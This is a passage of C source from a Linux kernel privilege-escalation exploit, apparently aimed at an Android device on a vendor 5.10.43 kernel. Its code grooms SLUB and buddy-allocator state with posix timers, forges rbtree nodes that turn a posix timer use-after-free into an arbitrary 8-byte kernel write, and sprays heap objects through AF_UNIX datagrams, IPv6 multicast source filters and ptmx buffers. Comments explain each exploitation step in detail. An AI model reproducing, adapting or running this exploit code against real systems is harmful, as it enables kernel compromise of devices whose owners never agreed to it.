    size_t nl = strlen(name);
    int ret = -1;

    if (!f)
        return -1;
    while (fgets(l, sizeof l, f)) {
        unsigned a = 0, u = 0, sz = 0, ops = 0, pps = 0, as = 0, ns = 0;
        if (strncmp(l, name, nl) || l[nl] != ' ')
            continue;
        if (sscanf(l, "%*s %u %u %u %u %u : tunables %*u %*u %*u "
                      ": slabdata %u %u", &a, &u, &sz, &ops, &pps, &as,
                   &ns) == 7) {
            *active = (long)a;
            *objs = (long)u;
            ret = 0;
        }
        break;
    }
    fclose(f);
    return ret;
}

/* fd-based slabinfo reader.  Between the free of the victim slab and the spray
 * we must not perform a single open(): every open allocates a filp, and filp is
 * a 320-byte order-1 slab -- exactly the block we are trying to keep at the head
 * of free_area[1].  So the fd is opened before the window and re-read here. */
static int slab_line_fd(int fd, const char *name, long *active, long *objs,
                        long *slabs)
{
    static char buf[128 * 1024];
    size_t nl = strlen(name);
    size_t got = 0;
    ssize_t r;

    if (fd < 0)
        return -1;
    if (lseek(fd, 0, SEEK_SET) < 0)
        return -1;
    while (got < sizeof buf - 1) {
        r = read(fd, buf + got, sizeof buf - 1 - got);
        if (r <= 0)
            break;
        got += (size_t)r;
    }
    buf[got] = 0;
    {
        char *p = buf;
        while (p && *p) {
            char *e = strchr(p, '\n');
            if (e)
                *e = 0;
            if (!strncmp(p, name, nl) && p[nl] == ' ') {
                unsigned a = 0, u = 0, sz = 0, op = 0, pp = 0, as = 0, ns = 0;
                if (sscanf(p, "%*s %u %u %u %u %u : tunables %*u %*u %*u "
                              ": slabdata %u %u", &a, &u, &sz, &op, &pp, &as,
                           &ns) == 7) {
                    if (active)
                        *active = (long)a;
                    if (objs)
                        *objs = (long)u;
                    if (slabs)
                        *slabs = (long)ns;
                    return 0;
                }
                return -1;
            }
            p = e ? e + 1 : NULL;
        }
    }
    return -1;
}

static void dump_slab(const char *tag)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    char line[512];
    if (!f) {
        logf_("  slab[%s]: unreadable\n", tag);
        return;
    }
    while (fgets(line, sizeof(line), f)) {
        if (!strncmp(line, "posix_timers_cache", 18)) {
            unsigned a = 0, n = 0, sz = 0, ops = 0, pps = 0, as = 0, ns = 0;
            if (sscanf(line, "%*s %u %u %u %u %u : tunables %*u %*u %*u "
                             ": slabdata %u %u", &a, &n, &sz, &ops, &pps,
                       &as, &ns) == 7)
                logf_("  slab[%s]: active=%u objs=%u objsize=%u/slab=%u "
                      "pages=%u slabs=%u\n", tag, a, n, sz, ops, pps, ns);
            else
                logf_("  slab[%s]: %s", tag, line);
            break;
        }
    }
    fclose(f);
}

static timer_t g_prefill[PREFILL_MAX];
static int g_prefill_n;

/* The victim k_itimer is allocated by the exec thread, which is pinned to
 * CPU 5, and SLUB serves that allocation from CPU 5's *active slab*.  Our
 * prefill therefore has to fill that same slab, otherwise the victim lands in a
 * slab shared with other processes' timers and can never become empty (and
 * therefore never be returned to the buddy allocator). */
struct prefill_arg { int n; };

static void *prefill_thread(void *arg)
{
    struct sigevent ev;
    struct prefill_arg *pa = arg;
    int i;

    pin_cpu(5);
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (i = 0; i < pa->n; i++)
        if (timer_create(CLOCK_MONOTONIC, &ev, &g_prefill[i]) != 0)
            break;
    g_prefill_n = i;
    return NULL;
}

static int prefill_on_cpu5(int n)
{
    pthread_t th;
    struct prefill_arg pa;
    if (n > PREFILL_MAX)
        n = PREFILL_MAX;
    pa.n = n;
    g_prefill_n = 0;
    if (pthread_create(&th, NULL, prefill_thread, &pa) != 0)
        return 0;
    pthread_join(th, NULL);
    return g_prefill_n;
}

/* Append more timers on CPU 5 (same allocation stream, so index order still
 * follows allocation order).  Used by the reclaim-path diagnostics. */
static void *prefill_more_thread(void *arg)
{
    struct prefill_arg *pa = arg;
    struct sigevent ev;
    int i;

    pin_cpu(5);
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (i = 0; i < pa->n && g_prefill_n < PREFILL_MAX; i++) {
        if (timer_create(CLOCK_MONOTONIC, &ev, &g_prefill[g_prefill_n]) != 0)
            break;
        g_prefill_n++;
    }
    return NULL;
}

static int prefill_continue(int n)
{
    pthread_t th;
    struct prefill_arg pa;
    int before = g_prefill_n;

    pa.n = n;
    if (pthread_create(&th, NULL, prefill_more_thread, &pa) != 0)
        return 0;
    pthread_join(th, NULL);
    return g_prefill_n - before;
}

static int prefill_timers(int n)
{
    struct sigevent ev;
    int i;

    if (n > PREFILL_MAX)
        n = PREFILL_MAX;
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (i = 0; i < n; i++)
        if (timer_create(CLOCK_MONOTONIC, &ev, &g_prefill[i]) != 0)
            break;
    g_prefill_n = i;
    return i;
}

static void free_prefill(void)
{
    if (g_guarded) {
        /* the current round keeps its remaining prefill objects allocated on
         * purpose: they are the order-1 guard slabs around the victim slab */
        g_prefill_n = 0;
        g_guarded = 0;
        return;
    }
    for (int i = 0; i < g_prefill_n; i++)
        timer_delete(g_prefill[i]);
    g_prefill_n = 0;
}

/* ------------------------------------------------------------------------
 * Pageblock grooming.
 *
 * The whole reclaim problem reduces to *which* free_area[] list a discarded
 * slab page goes back to: __free_one_page() uses get_pfnblock_migratetype(), so
 * a slab page that was carved out of a MIGRATE_MOVABLE pageblock returns to
 * free_area[1][MOVABLE] -- a list no slab allocation ever looks at, because
 * every slab cache allocates UNMOVABLE (or RECLAIMABLE) pages.
 *
 * A pageblock only gets relabelled when the allocator *steals* it, and
 * can_steal_fallback() demands order >= pageblock_order/2 == 4.  order-1 slab
 * allocations therefore never fix the label; a big UNMOVABLE allocation does.
 *
 * dup2() to a huge fd number expands the fdtable: alloc_fdtable() does
 * kvmalloc(nr * sizeof(struct file *)) with GFP_KERNEL, so 8192 slots is a
 * 64 KiB -> order-4 UNMOVABLE allocation, 16384 -> order-5, 32768 -> order-6.
 * Each one that has to fall back steals a pageblock and relabels it UNMOVABLE,
 * and the unused remainder of that pageblock is left on the UNMOVABLE free
 * lists -- where the next burst of order-1 slab allocations can descend into
 * it.  Cost: one filp, no memory worth mentioning.
 * ---------------------------------------------------------------------- */
static int skb_spray(uint64_t target, int nsock, int per);

static int g_groom_marks;

static void groom_pageblocks(int enable)
{
    static const int targets[3] = { 8191, 16383, 32767 };
    int i;

    g_groom_marks = 0;
    if (enable <= 0)
        return;
    if (enable >= 2) {
        /* mode 2: drain the high-order UNMOVABLE free lists with ~77 MiB of
         * order-3 kmalloc-8k objects first.  Once the UNMOVABLE lists at all
         * orders are empty, the next UNMOVABLE request has to fall back, and
         * __rmqueue_fallback() + steal_suitable_fallback() then relabels a
         * half-free MOVABLE pageblock as MIGRATE_UNMOVABLE -- which is the only
         * way to get slab pages whose frees go back onto the UNMOVABLE lists.
         * Those skbs stay queued (that is what keeps the lists drained). */
        int total = 0;
        for (i = 0; i < 40; i++)
            total += skb_spray(0, 8, 40);
        logf_("  groom2: %d queued skb objects (%.0f MiB) to force fallback\n",
              total, (double)total * 8192.0 / (1024.0 * 1024.0));
    }
    if (enable >= 3) {
        /* mode 3: do the expansion in a *child* and let it exit, so the
         * order-4/5/6 arrays are freed again.  Holding them in this process
         * (mode 1) keeps the relabelled pageblocks pinned, which is why the
         * posix cache never grew into one: the point is that the freed
         * high-order block lands on free_area[N][UNMOVABLE] (its pageblock was
         * relabelled by the whole-block steal), and the next burst of order-1
         * slab allocations then splits *that* block.  The posix slabs are then
         * born in an UNMOVABLE pageblock, so their discard returns to
         * free_area[1][UNMOVABLE] -- the list the kmalloc-256 spray reads. */
        pid_t c = fork();
        if (c == 0) {
            for (i = 0; i < 3; i++)
                if (dup2(0, targets[i]) < 0)
                    break;
            _exit(0);
        }
        if (c > 0) {
            int st = 0;
            waitpid(c, &st, 0);
            g_groom_marks = 3;
        }
        logf_("  groom3: forked fdtable expansion, arrays released "
              "(order-4/5/6 -> UNMOVABLE lists)\n");
        return;
    }
    for (i = 0; i < 3; i++) {
        if (dup2(0, targets[i]) < 0)
            break;
        g_groom_marks++;
    }
    logf_("  groom: fdtable expanded x%d (order-4/5/6 UNMOVABLE steals)\n",
          g_groom_marks);
}

/* free_prefill_tail() -- kept for the MED_SKB/MED_PTMX paths.
 *
 * Two separate things have to be right here, both measured on the device with
 * tailtest:
 *
 *  - Freeing the whole prefill returns ~470 slabs at once; they coalesce into
 *    multi-MB blocks that no order-1 request ever descends to.  Freeing only the
 *    tail keeps the victim's slab an isolated order-1 block.
 *
 *  - SLUB parks an emptied slab *frozen* on the per-CPU partial list and a
 *    frozen slab is never discarded; only put_cpu_partial(drain) -- which fires
 *    once more than cpu_partial (13) slabs have been frozen -- pushes them out.
 *    So we need >13 slabs' worth of frees, and the victim's slab must already be
 *    empty when that drain happens.  The victim's slab is the one holding the
 *    last prefill objects, so the tail is freed back-to-front: the victim's slab
 *    empties first, the following slabs freeze and trip the drain, and the drain
 *    then discards the already-empty victim slab.  (Forward order lets the drain
 *    fire before the last slab is even touched, and that slab then freezes on
 *    its own with nothing left to force it out.) */
static int free_prefill_tail(int n)
{
    int freed = 0;

    if (n > g_prefill_n)
        n = g_prefill_n;
    for (int i = g_prefill_n - 1; i >= g_prefill_n - n; i--) {
        if (timer_delete(g_prefill[i]) == 0)
            freed++;
    }
    g_prefill_n -= n;
    return freed;
}

/* Freeing everything and then churning empties SLUB's partial list so the next
 * slab that becomes empty is returned to the buddy allocator instead of being
 * parked on the partial list. */
/* The victim's slab is CPU 5's *active* slab when it becomes empty, and SLUB
 * never discards an active slab -- it just keeps it around.  Filling it and then
 * pushing past it makes SLUB deactivate it (it goes to the full list), so the
 * subsequent free empties a non-active slab, which __slab_free() hands straight
 * to the buddy allocator (nr_partial is far above min_partial by then). */
static void *refill_free_thread(void *arg)
{
    static timer_t tmp[4 * TIMER_OBJS_PER_SLAB];
    struct sigevent ev;
    int n = (int)(long)arg;
    int i;

    pin_cpu(5);
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (i = 0; i < n; i++)
        if (timer_create(CLOCK_MONOTONIC, &ev, &tmp[i]) != 0)
            break;
    for (int j = 0; j < i; j++)
        timer_delete(tmp[j]);
    return NULL;
}

static void refill_free_on_cpu5(int n)
{
    pthread_t th;
    if (n > 4 * TIMER_OBJS_PER_SLAB)
        n = 4 * TIMER_OBJS_PER_SLAB;
    if (pthread_create(&th, NULL, refill_free_thread, (void *)(long)n) == 0)
        pthread_join(th, NULL);
}

/* ------------------------------------------------------------------------
 * Pushers: 29 timers allocated *after* the victim, from the same CPU.
 *
 * SLUB only discards an empty slab through __slab_free()'s
 * "!new.inuse && nr_partial >= min_partial" branch.  A slab that becomes empty
 * while it is still the CPU's *active* slab never takes that branch: it is
 * deactivated and parked (frozen) on c->partial instead, where nothing will
 * evaluate it again (cpu_partial for this size class is 13 objects).
 *
 * Allocating 29 objects after the victim fills the victim's slab and forces
 * ___slab_alloc() -> deactivate_slab() on it, moving the active slab elsewhere.
 * From then on every free that empties it goes through the discard path.
 *
 * 29 pushers are NOT enough: they only deactivate the victim's slab, which then
 * parks *frozen* on c->partial, and a frozen slab that empties takes SLUB's
 * `if (likely(!n))` branch (objects go to the CPU freelist, no discard).  The
 * per-CPU partial list only overflows once ~cpu_partial objects have been
 * parked there, i.e. after two more slabs are deactivated -- so push ~3 slabs
 * (89+) to get the victim's slab unfrozen onto the node partial list, where an
 * emptying free does discard it.
 * ---------------------------------------------------------------------- */
static timer_t g_push[192];
static int g_push_n;

static void *push_thread(void *arg)
{
    struct sigevent ev;
    int n = (int)(long)arg;
    int i;

    pin_cpu(5);
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (i = 0; i < n; i++)
        if (timer_create(CLOCK_MONOTONIC, &ev, &g_push[i]) != 0)
            break;
    g_push_n = i;
    return NULL;
}

static int push_timers(int n)
{
    pthread_t th;
    if (n > 192)
        n = 192;
    g_push_n = 0;
    if (pthread_create(&th, NULL, push_thread, (void *)(long)n) != 0)
        return 0;
    pthread_join(th, NULL);
    return g_push_n;
}

static void free_pushers(void)
{
    for (int i = 0; i < g_push_n; i++)
        timer_delete(g_push[i]);
    g_push_n = 0;
}

static void churn_timers(int n)
{
    struct sigevent ev;
    static timer_t tmp[CHURN];
    int i;

    if (n > CHURN)
        n = CHURN;
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (i = 0; i < n; i++)
        if (timer_create(CLOCK_MONOTONIC, &ev, &tmp[i]) != 0)
            break;
    for (int j = 0; j < i; j++)
        timer_delete(tmp[j]);
}

/* ---------------- payload ----------------
 *
 * Primitive (vendor 5.10.43, lib/timerqueue.c:63 + rbtree_augmented.h:225):
 *
 *   release_task(victim) -> __exit_signal -> posix_cpu_timers_exit(tsk)
 *     -> cleanup_timers(&tsk->posix_cputimers)
 *       -> cleanup_timerqueue(&base->tqhead):
 *            while ((node = timerqueue_getnext(head))) {
 *                timerqueue_del(head, node);
 *                ctmr = container_of(node, struct cpu_timer, node);
 *                ctmr->head = NULL;
 *            }
 *
 *   timerqueue_del -> rb_erase_cached(node, &head->rb_root) ->
 *   rb_erase(node, &head->rb_root.rb_root) -> __rb_erase_augmented():
 *
 *     child = node->rb_right      tmp = node->rb_left
 *     if (!tmp)            ... "write root" arm, no arbitrary target
 *     else if (!child) {                      <-- the arm we want
 *             tmp->__rb_parent_color = pc = node->__rb_parent_color;
 *             parent = __rb_parent(pc);       (NULL for pc == 0)
 *             __rb_change_child(node, tmp, NULL, root);
 *             rebalance = NULL;               (no __rb_erase_color)
 *     }
 *
 *   i.e. with  pc = node+0x00 = 0, rb_right = node+0x08 = 0,
 *              rb_left = node+0x10 = T:
 *
 *             *(u64 *)T = 0        <- arbitrary 8-byte NULL write
 *
 *   and T is never dereferenced (rb_next() returns NULL through the
 *   parent==NULL path, rebalance is NULL, __rb_change_child only stores).
 *
 * So the fake node needs exactly three qwords:
 *   node + 0x00 = 0    pc:       red, parent NULL (no WARN_ON_ONCE, no rb_next walk)
 *   node + 0x08 = 0    rb_right: must be NULL so the "child is rb_left" arm is taken
 *   node + 0x10 = T    rb_left:  the write target
 *
 * (node + 0x18 expires and node + 0x20 head are not read on this path --
 *  cpu_timer_dequeue()/collect_timerqueue(), which would use them, are only
 *  reachable from a *live* task's tick, and the victim thread is already dead.)
 *
 * 3 qwords = 24 bytes, the slot stride is 0x118, so the per-slot grids never
 * collide with each other. */
static uint64_t g_poison;   /* non-zero: fill everything except the grid with it */
static int g_poison_all;    /* fill *everything*, grid included: any reclaim of the
                             * victim slot then faults, which is the only reliable
                             * "did the spray land?" detector we have */

static void put64(unsigned char *buf, size_t len, size_t off, uint64_t v)
{
    if (off + 8 <= len)
        memcpy(buf + off, &v, 8);
}

/* Emit the 3-qword grid for all 29 slot positions, expressed in the coordinates
 * of one object of the reclaiming medium:
 *   objsz = object size class (8192 for a kmalloc-8k skb data area, 2048 for a
 *           kmalloc-2k tty flip buffer, ...)
 *   hdr   = bytes at the start of the object we cannot write
 * A stale node lives at slab offset k*0x118 + 0x80; inside an object of size
 * `objsz` that is (k*0x118 + 0x80) % objsz, at payload byte (that - hdr).
 *
 * For the skb medium objsz == the whole 8 KiB posix slab, so the mapping is
 * exact: one kmalloc-8k object covers one posix_timers_cache slab completely and
 * no residue math is involved. */
static void build_grid(unsigned char *buf, size_t len, size_t hdr, size_t objsz,
                       uint64_t target)
{
    if (g_poison || g_poison_all) {
        uint64_t pv = g_poison ? g_poison : 0xdead000000001000ULL;
        /* Decisive probe: everything outside the grid carries a non-canonical
         * pointer.  If the stale node lands on the grid we get the clean NULL
         * write; if it lands anywhere else the erase dereferences the poison and
         * faults, proving the slot was ours.  No fault at all => the spray never
         * reclaimed the slab page. */
        for (size_t o = 0; o + 8 <= len; o += 8)
            memcpy(buf + o, &pv, 8);
        if (g_poison_all)
            return;      /* every position faults: maximal detector */
    } else {
        memset(buf, 0, len);
    }
    for (int k = 0; k < TIMER_OBJS_PER_SLAB; k++) {
        size_t o = ((size_t)k * TIMER_STRIDE + TIMER_NODE_OFF) % objsz;

        if (o < hdr || o - hdr + 0x18 > len)
            continue;      /* node in the medium's header / past our data */
        put64(buf, len, o - hdr + 0x00, 0);      /* pc       */
        put64(buf, len, o - hdr + 0x08, 0);      /* rb_right */
        put64(buf, len, o - hdr + 0x10, target); /* rb_left = T */
    }
}

/* 4 KiB anon page variant (kept for the --poison diagnostic; anon faults are
 * MOVABLE and therefore never take a freed slab page). */
static void build_payload(unsigned char *buf, size_t len, uint64_t target)
{
    build_grid(buf, len, 0, PAGE, target);
}

static int g_spray_n;

#define SPRAY_MAX_SLOTS 220000
static unsigned char *g_spray_slots[SPRAY_MAX_SLOTS];

/* Appends `npages` fresh anonymous pages carrying the payload.  Called several
 * times per round: the victim slab can return to the buddy allocator at an
 * unpredictable moment (it depends on when k_itimer_rcu_free() runs relative to
 * our drain), so we keep offering pages instead of spraying once. */
static int spray_pages(uint64_t target, int npages)
{
    unsigned char *payload = malloc(PAGE);

    if (!payload)
        return 0;
    build_payload(payload, PAGE, target);

    for (int i = 0; i < npages && g_spray_n < SPRAY_MAX_SLOTS; i++) {
        unsigned char *p = mmap(NULL, PAGE, PROT_READ | PROT_WRITE,
                                MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
        if (p == MAP_FAILED)
            break;
        memcpy(p, payload, PAGE);
        g_spray_slots[g_spray_n++] = p;
    }
    free(payload);
    return g_spray_n;
}

/* ------------------------------------------------------------------------
 * skb spray: the reclaim medium that matches the freed slab.
 *
 * A queued AF_UNIX SOCK_DGRAM datagram goes through __alloc_skb() ->
 * kmalloc_reserve(SKB_DATA_ALIGN(len + sizeof(skb_shared_info))), so a 7872 byte
 * datagram allocates a **kmalloc-8k** object.  Measured on this device:
 * kmalloc-8k is 8192/4 objs/8 pages -> order-3 (32 KiB) slabs, the user data is
 * copied at offset 0 of the object, and the object stays allocated while the
 * datagram is queued and never received.
 *
 * The geometry is what makes this the right medium: a posix_timers_cache slab is
 * one order-1 (8 KiB) block, and an order-3 kmalloc-8k slab is four *exactly*
 * 8 KiB objects, so a posix slab that ends up inside such a slab coincides
 * 1:1 with one of the objects -- the payload covers the whole victim slab, no
 * residue math, no partial slots.  Only slot 28 (node at 0x1F20) reaches into
 * the skb_shared_info tail and stays uncovered (1/29).
 *
 * kmalloc-8k had only ~30 free objects on this device, so the very first few
 * KB of spray force brand new slabs -- which the buddy hands out LIFO, i.e. the
 * blocks that SLUB just returned from posix_timers_cache.
 * ---------------------------------------------------------------------- */
#define SKB_LEN 7872
#define SKB_MAX_FDS 2048

static int g_skb_fds[SKB_MAX_FDS];
static int g_skb_nfds;
static int g_skb_sent;

/* ------------------------------------------------------------------------
 * IPv6 multicast source-filter medium -- the medium that actually matches the
 * victim's slab *order*.
 *
 *   setsockopt(IPPROTO_IPV6, MCAST_MSFILTER) with gf_numsrc = 15
 *     -> ip6_mc_msfilter() -> sock_kmalloc(ip6_mc_sf_socklist_size(15))
 *     -> 8 + 15 * 16 = 248 bytes  =>  kmalloc-256
 *
 * Measured on this device: kmalloc-256 is 256 bytes / 32 objects / 2 pages, i.e.
 * order-1 -- byte for byte the same slab geometry as posix_timers_cache.  That
 * is the whole point: the freed victim slab goes to the head of
 * free_area[1][UNMOVABLE] and the very next kmalloc-256 slab allocation takes it
 * (add_to_free_list() is list_add == LIFO), with no coalescing and no descending
 * through higher orders required.
 *
 * Object layout: [0,8) sl_max/sl_count (kernel written), [8,248) the 15
 * in6_addr entries = 240 fully controlled bytes, [248,256) stale.  So the fake
 * node is placeable when (k*0x118+0x80) % 256 falls in [8,224]: 25 of the 29
 * slots.  The 4 leftovers are the reason this still is not a one-shot.
 * ---------------------------------------------------------------------- */
#define MSF_NUMSRC 15
#define MSF_BYTES (MSF_NUMSRC * 16)
#define MSF_OBJ 256UL
#define MSF_HDR 8UL
/* One socket can join up to ipv6_max_memberships (20) groups and carries one
 * source-filter list per group, so a socket is worth 20 payload objects -- which
 * is what lets the spray allocate ~900 fresh order-1 slabs without needing
 * 30k file descriptors. */
#define MSF_GROUPS 1
#define MSF_MAX 2400
#define MCAST_MSFILTER_SO 48
#define MCAST_INCLUDE_FM 1

struct gf_u {
    unsigned int gf_interface;
    struct sockaddr_storage gf_group;
    unsigned int gf_fmode;
    unsigned int gf_numsrc;
    /* room for the largest source list we use (63 -> kmalloc-1k class).  It
     * used to be MSF_NUMSRC (15) which the 31/63-source sprays then overran --
     * a stack smash that showed up as "usleep() hangs forever". */
    struct sockaddr_storage gf_slist[64];
};

#define GF_OPTLEN(n) \
    (sizeof(struct gf_u) - (64 - (n)) * sizeof(struct sockaddr_storage))

static int g_msf_fd[MSF_MAX];
static int g_msf_joined;       /* sockets created + joined */
static int g_msf_slot;         /* next (socket, group) pair to filter */
static int g_msf_groups_ok = MSF_GROUPS;
static unsigned g_msf_ifidx = 2;   /* dummy0; falls back handled by caller */

static void msf_group(int slot, struct in6_addr *out)
{
    char buf[32];

    snprintf(buf, sizeof buf, "ff3e::%x", slot + 1);
    inet_pton(AF_INET6, buf, out);
}

/* Pick an interface that actually accepts the join.  Done once, on a throw-away
 * socket: joining twice on the same socket returns EADDRINUSE, so the probe must
 * not share the socket with the real join. */
static int msf_pick_if(void)
{
    unsigned try_if[4];
    struct ipv6_mreq mreq;

    try_if[0] = g_msf_ifidx;
    try_if[1] = 2;
    try_if[2] = 40;
    try_if[3] = 1;
    memset(&mreq, 0, sizeof mreq);
    inet_pton(AF_INET6, "ff3e::1234", &mreq.ipv6mr_multiaddr);
    for (int t = 0; t < 4; t++) {
        int s = socket(AF_INET6, SOCK_DGRAM, 0);
        int e;
        if (s < 0)
            return -1;
        mreq.ipv6mr_interface = try_if[t];
        if (setsockopt(s, IPPROTO_IPV6, IPV6_JOIN_GROUP, &mreq, sizeof mreq) ==
            0) {
            close(s);
            g_msf_ifidx = try_if[t];
            return 0;
        }
        e = errno;
        close(s);
        if (t == 3)
            logf_("  [!] msf join failed on all interfaces (last=%d %s)\n", e,
                  strerror(e));
    }
    return -1;
}

/* Create and JOIN the sockets *before* the reclaim window: a fresh socket
 * allocates filp/inode/dentry and an ip6_mc_socklist, any of which is an
 * order-1 allocation that would steal the block we are about to free.  Only the
 * MSFILTER setsockopt (the 248-byte socklist) is done inside the window. */
static int msf_prepare(int n)
{
    struct ipv6_mreq mreq;
    int made = 0;
    int want;

    if (g_msf_joined == 0 && msf_pick_if() != 0)
        return 0;

    /* cumulative: every round needs another `n` sockets, and earlier rounds'
     * sockets must stay open (they hold payload objects) */
    want = g_msf_joined + n;
    for (; g_msf_joined < want && g_msf_joined < MSF_MAX; g_msf_joined++) {
        int s = socket(AF_INET6, SOCK_DGRAM, 0);
        int e, slot;

        if (s < 0) {
            logf_("  [!] msf socket: %d %s\n", errno, strerror(errno));
            break;
        }
        memset(&mreq, 0, sizeof mreq);
        mreq.ipv6mr_interface = g_msf_ifidx;
        for (slot = 0; slot < MSF_GROUPS; slot++) {
            msf_group(slot, &mreq.ipv6mr_multiaddr);
            if (setsockopt(s, IPPROTO_IPV6, IPV6_JOIN_GROUP, &mreq,
                           sizeof mreq) != 0) {
                e = errno;
                logf_("  [!] msf join slot%d: %d %s\n", slot, e, strerror(e));
                break;
            }
        }
        if (slot == 0) {
            close(s);
            break;
        }
        g_msf_fd[g_msf_joined] = s;
        if (slot < MSF_GROUPS)
            g_msf_groups_ok = slot;   /* interface refused some groups */
        made++;
    }
    return made;
}

/* One 248/504/1016-byte socklist object per (socket, group) pair, with `numsrc`
 * sources selecting the size class:
 *   numsrc 15 -> 8+240  = 248  -> kmalloc-256 (order-1)
 *   numsrc 31 -> 8+496  = 504  -> kmalloc-512 (order-2)
 *   numsrc 63 -> 8+1008 = 1016 -> kmalloc-1k  (order-3)
 * Spraying all three covers every merge outcome of the freed slabs: an isolated
 * emptied slab stays order-1, two adjacent ones merge to order-2, four to
 * order-3 -- and a request only ever takes a block of exactly its own order from
 * the head of the corresponding free_area list. */
static size_t class_of(size_t bytes)
{
    size_t c = 8;

    while (c < bytes)
        c <<= 1;
    return c;
}

static int msf_apply_n(int count, uint64_t target, int numsrc)
{
    unsigned char pl[64 * 16];
    struct gf_u gf;
    size_t bytes = (size_t)numsrc * 16;
    size_t objsz = class_of(bytes + MSF_HDR);
    int ok = 0;

    if (numsrc <= 0 || numsrc > 64)
        return 0;
    build_grid(pl, bytes, MSF_HDR, objsz, target);
    memset(&gf, 0, sizeof gf);
    gf.gf_interface = g_msf_ifidx;
    gf.gf_fmode = MCAST_INCLUDE_FM;
    gf.gf_numsrc = (unsigned)numsrc;
    for (int k = 0; k < numsrc; k++) {
        struct sockaddr_in6 *s6 = (struct sockaddr_in6 *)&gf.gf_slist[k];
        s6->sin6_family = AF_INET6;
        memcpy(&s6->sin6_addr, pl + k * 16, 16);
    }

    while (ok < count) {
        int sock = g_msf_slot / MSF_GROUPS;
        int slot = g_msf_slot % MSF_GROUPS;

        if (sock >= g_msf_joined)
            break;
        ((struct sockaddr_in6 *)&gf.gf_group)->sin6_family = AF_INET6;
        msf_group(slot, &((struct sockaddr_in6 *)&gf.gf_group)->sin6_addr);
        if (setsockopt(g_msf_fd[sock], IPPROTO_IPV6, MCAST_MSFILTER_SO, &gf,
                       GF_OPTLEN(numsrc)) != 0)
            break;
        g_msf_slot++;
        ok++;
    }
    return ok;
}

/* Spread `count` objects over the three size classes. */
static int msf_apply(int count, uint64_t target)
{
    static const int classes[3] = { 15, 31, 63 };
    int per = count / 3;
    int ok = 0;

    if (per < 1)
        per = 1;
    for (int i = 0; i < 3; i++)
        ok += msf_apply_n(per, target, classes[i]);
    return ok;
}

/* ------------------------------------------------------------------------
 * ptmx medium (fallback -- geometry is much worse than skb's).
 *
 * tty_buffer_alloc() does  size = ALIGN_MASK(n, 255);  kmalloc(0x20 + 2*size)
 * (drivers/tty/tty_buffer.c:161,175, struct tty_buffer header is 0x20 bytes and
 * the payload starts at b->data == object + 0x20).
 *
 *   n <= 256   -> kmalloc(544)  -> kmalloc-1k.  Measured: kmalloc-1k has ~5700
 *                                  free objects, and a uid 2000 process can hold
 *                                  at most ~4095 ptys, so the spray can never
 *                                  reach a fresh slab.  Unusable.
 *   257..512   -> kmalloc(1056) -> kmalloc-2k (2048/16 objs/8 pages, order-3).
 *                                  ~586 free objects today => 3900 ptys do force
 *                                  new slabs.
 *
 * So: write exactly 512 bytes.  Our bytes then cover object offsets [0x20,0x220)
 * of a 2048 byte object, and a node at (k*0x118+0x80) % 2048 is only reachable
 * when it lands in that window (~24% of the slots, and slots 22 apart collide).
 * That is why skb is the primary medium.
 * ---------------------------------------------------------------------- */
#define PTMX_HDR 0x20UL
#define PTMX_OBJ 2048UL
#define PTMX_LEN 512
#define PTMX_MAX_FDS 4200

static int g_ptmx_fds[PTMX_MAX_FDS];
static int g_ptmx_n;
static int g_ptmx_per_stage = 200;

/* The pty subsystem is capped (~4095 ptys system wide, /proc/sys/kernel/pty/*
 * is unreadable for uid 2000), so the budget has to be spread over the spray
 * stages instead of being burned in the first one. */
static void ptmx_reset_budget(int total, int stages)
{
    for (int i = 0; i < g_ptmx_n; i++)
        close(g_ptmx_fds[i]);      /* previous round's objects: pages are ours */
    g_ptmx_n = 0;
    if (stages < 1)
        stages = 1;
    if (total > PTMX_MAX_FDS)
        total = PTMX_MAX_FDS;
    g_ptmx_per_stage = total / stages;
    if (g_ptmx_per_stage < 1)
        g_ptmx_per_stage = 1;
}

static int ptmx_spray(uint64_t target, int n)
{
    unsigned char pl[PTMX_LEN];
    int ok = 0;

    build_grid(pl, sizeof pl, PTMX_HDR, PTMX_OBJ, target);
    for (int i = 0; i < n && g_ptmx_n < PTMX_MAX_FDS; i++) {
        int f = open("/dev/ptmx", O_RDWR | O_NOCTTY);
        if (f < 0)
            break;
        if (write(f, pl, sizeof pl) != (ssize_t)sizeof pl) {
            close(f);
            break;
        }
        g_ptmx_fds[g_ptmx_n++] = f;
        ok++;
    }
    logf_("  ptmx spray: +%d objects (total %d)\n", ok, g_ptmx_n);
    return ok;
}

static int skb_spray(uint64_t target, int nsock, int per)
{
    unsigned char *pl = malloc(8192);
    size_t alloc = 0;
    int sent = 0;

    if (g_medium == MED_PTMX)
        return ptmx_spray(target, g_ptmx_per_stage);

    if (!pl)
        return 0;
    /* objsz == 8192: one object is exactly one posix_timers_cache slab */
    build_grid(pl, SKB_LEN, 0, 8192, target);

    for (int i = 0; i < nsock; i++) {
        int sv[2];
        int snd = 1 << 20;
        if (socketpair(AF_UNIX, SOCK_DGRAM, 0, sv) != 0)
            break;
        setsockopt(sv[0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
        if (g_skb_nfds + 2 > SKB_MAX_FDS) {
            close(sv[0]);
            close(sv[1]);
            break;
        }
        g_skb_fds[g_skb_nfds++] = sv[0];
        g_skb_fds[g_skb_nfds++] = sv[1];
        for (int k = 0; k < per; k++) {
            ssize_t r = send(sv[0], pl, SKB_LEN, MSG_DONTWAIT | MSG_NOSIGNAL);
            if (r != SKB_LEN)
                break;               /* send buffer full */
            sent++;
            alloc += 8192;
        }
    }
    g_skb_sent += sent;
    free(pl);
    logf_("  skb spray: +%d queued objects (%.1f MiB), %d sockets, total %d\n",
          sent, (double)alloc / (1024.0 * 1024.0), g_skb_nfds / 2, g_skb_sent);
    return sent;
}

static void skb_release(void)
{
    for (int i = 0; i < g_skb_nfds; i++)
        close(g_skb_fds[i]);
    g_skb_nfds = 0;
    g_skb_sent = 0;
}

static void free_spray(void)
{
    for (int i = 0; i < g_spray_n; i++)
        munmap(g_spray_slots[i], PAGE);
